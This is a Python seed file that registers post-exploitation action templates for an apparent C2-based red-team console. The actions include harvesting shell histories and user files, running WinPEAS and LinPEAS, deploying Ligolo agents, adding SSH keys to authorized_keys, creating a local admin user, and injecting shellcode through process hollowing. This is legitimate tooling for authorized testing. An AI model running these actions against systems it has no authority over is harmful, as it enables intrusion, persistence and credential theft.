"""
Seed default action templates into the database.

To add a new action template, append a dict to DEFAULT_ACTIONS below.

Action template fields:
    id              Unique identifier (e.g. "win-collect-env", "linux-persist-ssh")
    name            Display name shown in the Operations UI
    group_name      Category group (e.g. "Collection", "Persistence", "Privilege Escalation")
    platform        Target OS: "windows" or "linux"
    description     Short description shown under the action name
    command_type    One of:
                      "execute"         - Run command directly (command = exe path, arguments = args list)
                      "upload_execute"  - Upload local file then execute (command = relative script path)
                      "powershell"      - Run via powershell.exe -EP Bypass (command = PS command string)
                      "python_module"   - Call a Python async function (command = "module.function_name")
    command         The executable, script path, PS command, or Python module path
    arguments       JSON-encoded list of arguments (or {} for python_module)
    requires_admin  Whether this action needs admin privileges on the target
    parameters      JSON-encoded list of parameter dicts for the UI form:
                      [{"name": "mode", "label": "Mode", "type": "select",
                        "options": ["basic", "extended"], "default": "extended"}]
                    Supported types: select, checkbox, textarea, password, number, text
                    Values are passed to the action via param__{action_id}__{param_name}

After adding entries here, restart the app and they'll be seeded automatically.
"""

import json
import logging
from ..core.database import get_db, execute_write

logger = logging.getLogger(__name__)

DEFAULT_ACTIONS = [
    # --- Windows: Discovery ---
    {
        "id": "win-discover-ps-history",
        "name": "Collect PS History",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Download PowerShell ConsoleHost_history.txt",
        "command_type": "python_module",
        "command": "collection.collect_ps_history",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-env",
        "name": "Collect Env Vars",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Collect environment variables via Sliver get_env",
        "command_type": "python_module",
        "command": "collection.collect_env_vars",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-files",
        "name": "Collect User Files",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Recursively collect interesting files from user directories",
        "command_type": "python_module",
        "command": "collection.collect_user_files",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([
            {"name": "max_file_size_mb", "label": "Max File Size (MB)", "type": "number", "default": "10"},
        ]),
    },
    {
        "id": "win-discover-root",
        "name": "Root Directory Listing",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "List contents of C:\\ root directory",
        "command_type": "execute",
        "command": "cmd.exe",
        "arguments": json.dumps(["/c", "dir", "C:\\"]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-discover-winpeas-v4",
        "name": "Run WinPEAS",
        "group_name": "Discovery",
        "platform": "windows",
        "description": "Execute WinPEAS for collection-focused enumeration",
        "command_type": "python_module",
        "command": "collection.run_winpeas",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["execute-assembly", "execute-shellcode"],
                "default": "execute-assembly",
            },
            {
                "name": "arguments",
                "label": "Checks (space-separated, empty = all)",
                "type": "text",
                "default": "windowscreds filesinfo browserinfo",
            },
            {
                "name": "fileanalysis",
                "label": "Include File Analysis (slow, runs separately with 30min timeout)",
                "type": "checkbox",
                "default": False,
            },
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    # --- Windows: Privilege Escalation ---
    {
        "id": "win-privesc-sysinfo",
        "name": "Collect systeminfo",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Collect systeminfo output for wes-ng analysis",
        "command_type": "execute",
        "command": "systeminfo.exe",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "win-privesc-check",
        "name": "PrivescCheck",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Run PrivescCheck.ps1 for privilege escalation vectors",
        "command_type": "upload_execute",
        "command": "scripts/PrivescCheck.ps1",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([
            {
                "name": "mode",
                "label": "Mode",
                "type": "select",
                "options": ["basic", "extended", "risky", "audit", "experimental"],
                "default": "extended",
            },
        ]),
    },
    {
        "id": "win-privesc-winpeas-v4",
        "name": "Run WinPEAS",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Execute WinPEAS for full privilege escalation enumeration",
        "command_type": "python_module",
        "command": "collection.run_winpeas",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["execute-assembly", "execute-shellcode"],
                "default": "execute-assembly",
            },
            {
                "name": "arguments",
                "label": "Checks (space-separated, empty = all)",
                "type": "text",
                "default": "",
            },
            {
                "name": "fileanalysis",
                "label": "Include File Analysis (slow, runs separately with 30min timeout)",
                "type": "checkbox",
                "default": False,
            },
            {"name": "filepath", "label": "Binary Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    # --- Windows: Persistence ---
    {
        "id": "win-persist-ligolo",
        "name": "Deploy Ligolo",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Upload and execute a Ligolo agent on the target",
        "command_type": "python_module",
        "command": "callback.deploy_ligolo",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 10,
        "parameters": json.dumps([
            {
                "name": "exec_method",
                "label": "Execution Method",
                "type": "select",
                "options": ["upload-execute", "sideload", "execute-shellcode"],
                "default": "upload-execute",
            },
            {"name": "filepath", "label": "Agent Path", "type": "text", "default": "{scripts_dir}"},
            {"name": "insecure", "label": "Insecure (skip TLS verify)", "type": "checkbox", "default": False},
        ]),
    },
    {
        "id": "win-persist-ssh",
        "name": "Add SSH Key",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Inject SSH public key into authorized_keys",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 20,
        "parameters": json.dumps([
            {"name": "ssh_public_key", "label": "SSH Public Key", "type": "textarea", "default": ""},
        ]),
    },
    {
        "id": "win-persist-admin",
        "name": "Create Admin User",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Create local admin user and add to Administrators group",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 30,
        "parameters": json.dumps([
            {"name": "admin_username", "label": "Username", "type": "text", "default": "svc_admin"},
            {"name": "admin_password", "label": "Password", "type": "password", "default": "Passw0rd!"},
        ]),
    },
    {
        "id": "win-persist-openssh",
        "name": "Enable OpenSSH",
        "group_name": "Persistence",
        "platform": "windows",
        "description": "Install and enable OpenSSH server service",
        "command_type": "python_module",
        "command": "persistence.run_persistence",
        "arguments": json.dumps({}),
        "requires_admin": True,
        "sort_order": 40,
        "parameters": json.dumps([]),
    },
    # --- Windows: Execution ---
    {
        "id": "win-exec-hollow",
        "name": "Hollow",
        "group_name": "Execution",
        "platform": "windows",
        "description": "EarlyBird process hollowing — inject shellcode into a hollowed process",
        "command_type": "python_module",
        "command": "execution.run_hollow",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "sort_order": 10,
        "parameters": json.dumps([
            {"name": "process", "label": "Process to Hollow", "type": "text", "default": "WerFault.exe"},
            {"name": "shellcode_path", "label": "Shellcode Path", "type": "text", "default": "{scripts_dir}"},
        ]),
    },
    {
        "id": "win-adpeas",
        "name": "ADPeas Enumeration",
        "group_name": "Privilege Escalation",
        "platform": "windows",
        "description": "Active Directory enumeration via ADPeas.ps1",
        "command_type": "python_module",
        "command": "adpeas.run_adpeas",
        "arguments": json.dumps({}),
        "requires_admin": False,
        "parameters": json.dumps([
            {
                "name": "modules",
                "label": "Modules",
                "type": "text",
                "default": "Domain,CA,Creds,Delegation,Accounts,Computer",
            },
        ]),
    },
    # --- Linux: Discovery ---
    {
        "id": "linux-discover-history",
        "name": "Collect Bash History",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Download .bash_history from user home",
        "command_type": "execute",
        "command": "/bin/cat",
        "arguments": json.dumps(["$HOME/.bash_history"]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    {
        "id": "linux-discover-env",
        "name": "Collect Env Vars",
        "group_name": "Discovery",
        "platform": "linux",
        "description": "Collect environment variables",
        "command_type": "execute",
        "command": "/usr/bin/env",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    # --- Linux: Privilege Escalation ---
    {
        "id": "linux-privesc-linpeas",
        "name": "LinPEAS",
        "group_name": "Privilege Escalation",
        "platform": "linux",
        "description": "Upload and execute LinPEAS for enumeration",
        "command_type": "upload_execute",
        "command": "scripts/linpeas.sh",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([]),
    },
    # --- Linux: Persistence ---
    {
        "id": "linux-persist-ssh",
        "name": "Add SSH Key",
        "group_name": "Persistence",
        "platform": "linux",
        "description": "Add SSH public key to authorized_keys",
        "command_type": "powershell",
        "command": "mkdir -p ~/.ssh && echo '{param.ssh_key}' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys",
        "arguments": json.dumps([]),
        "requires_admin": False,
        "parameters": json.dumps([
            {"name": "ssh_key", "label": "SSH Public Key", "type": "textarea", "default": ""},
        ]),
    },
]

# IDs of actions that have been removed or renamed — cleaned up on seed
_STALE_BUILTIN_IDS = [
    "win-collect-ps-history",
    "win-collect-env",
    "win-collect-files",
    "win-collect-root",
    "win-collect-winpeas",
    "win-callback",
    "linux-collect-history",
    "linux-collect-env",
    # v2: WinPEAS and Ligolo reworked with exec_method/filepath params
    "win-discover-winpeas",
    "win-persist-ligolo",
    # v3: WinPEAS split fileanalysis into separate flag, updated defaults
    "win-privesc-winpeas",
    # v4: WinPEAS splits windowscreds into separate in-process run
    "win-discover-winpeas-v3",
    "win-privesc-winpeas-v3",
]


def seed_default_actions():
    """Insert default action templates if they don't already exist.

    Also removes stale built-in actions that have been renamed or deleted.
    """
    db = get_db()

    # Clean up stale built-in actions
    for stale_id in _STALE_BUILTIN_IDS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ? AND is_builtin = 1",
            (stale_id,),
        ).fetchone()
        if existing:
            execute_write("DELETE FROM action_templates WHERE id = ?", (stale_id,))
            logger.info(f"Removed stale built-in action: {stale_id}")

    # Update existing built-in actions to match current definitions
    for action in DEFAULT_ACTIONS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ? AND is_builtin = 1",
            (action["id"],),
        ).fetchone()
        if existing:
            execute_write(
                "UPDATE action_templates SET name=?, group_name=?, platform=?, description=?, "
                "command_type=?, command=?, arguments=?, requires_admin=?, parameters=?, sort_order=? "
                "WHERE id=? AND is_builtin=1",
                (
                    action["name"],
                    action["group_name"],
                    action["platform"],
                    action["description"],
                    action["command_type"],
                    action["command"],
                    action["arguments"],
                    action["requires_admin"],
                    action["parameters"],
                    action.get("sort_order", 100),
                    action["id"],
                ),
            )

    inserted = 0
    for action in DEFAULT_ACTIONS:
        existing = db.execute(
            "SELECT id FROM action_templates WHERE id = ?", (action["id"],)
        ).fetchone()
        if not existing:
            execute_write(
                "INSERT INTO action_templates (id, name, group_name, platform, description, "
                "command_type, command, arguments, requires_admin, parameters, sort_order, is_builtin) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1)",
                (
                    action["id"],
                    action["name"],
                    action["group_name"],
                    action["platform"],
                    action["description"],
                    action["command_type"],
                    action["command"],
                    action["arguments"],
                    action["requires_admin"],
                    action["parameters"],
                    action.get("sort_order", 100),
                ),
            )
            inserted += 1
    if inserted:
        logger.info(f"Seeded {inserted} default action templates")
